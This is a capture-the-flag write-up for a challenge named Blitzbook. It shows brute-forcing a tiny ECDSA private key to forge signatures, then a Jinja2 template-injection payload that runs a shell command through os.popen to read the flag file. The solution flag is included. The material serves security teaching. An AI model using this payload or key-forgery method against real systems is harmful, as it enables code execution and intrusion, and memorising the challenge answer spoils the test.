# Blitzbook Writeup

## The gate

Blitzbook only hosts a page if `POST /submit` comes with an ECDSA/SHA-256
signature that verifies against the fixed P-256 public key from
`/public_key.pem`. Once a page is accepted it is rendered with
`render_template`, so any accepted HTML is Jinja2 server-side template injection.
The whole challenge is getting a valid signature for HTML you choose.

## The weak key

ECDSA on P-256 is not broken — but this key is. The private scalar `d` is tiny,
so we recover it by brute force: iterate `d = 1, 2, 3, …` and stop when
`d * G == Q` (the public point). Here `d = 67`. The flag name, "2 to the power of
two bits of entropy", is the nudge that the keyspace is minuscule.

```python
for d in range(1, 1_000_000):
    if ec.derive_private_key(d, ec.SECP256R1()).public_key().public_numbers() == Q:
        break  # d == 67
```

## Sign and inject

With `d` known we can sign anything. We sign a Jinja2 payload that reads the flag
sitting next to the app, upload it with the signature, and open the one-time
hosted page:

```python
payload = "{{ cycler.__init__.__globals__.os.popen('cat flag.txt').read() }}"
sig = ec.derive_private_key(67, ec.SECP256R1()).sign(
    payload.encode(), ec.ECDSA(hashes.SHA256())
)
```

The server normalizes CRLF to LF before verifying, so sign the LF form of the
payload (the solver sends plain `\n`).

```sh
python3 solve.py <CHALLENGE_HOST> 22030
```

`solve.py` needs `requests` and `cryptography`. Flag:
`CYBLTZ2026{2_t0_th3_p0w3r_of_tw0_b1ts_of_entr0py}`
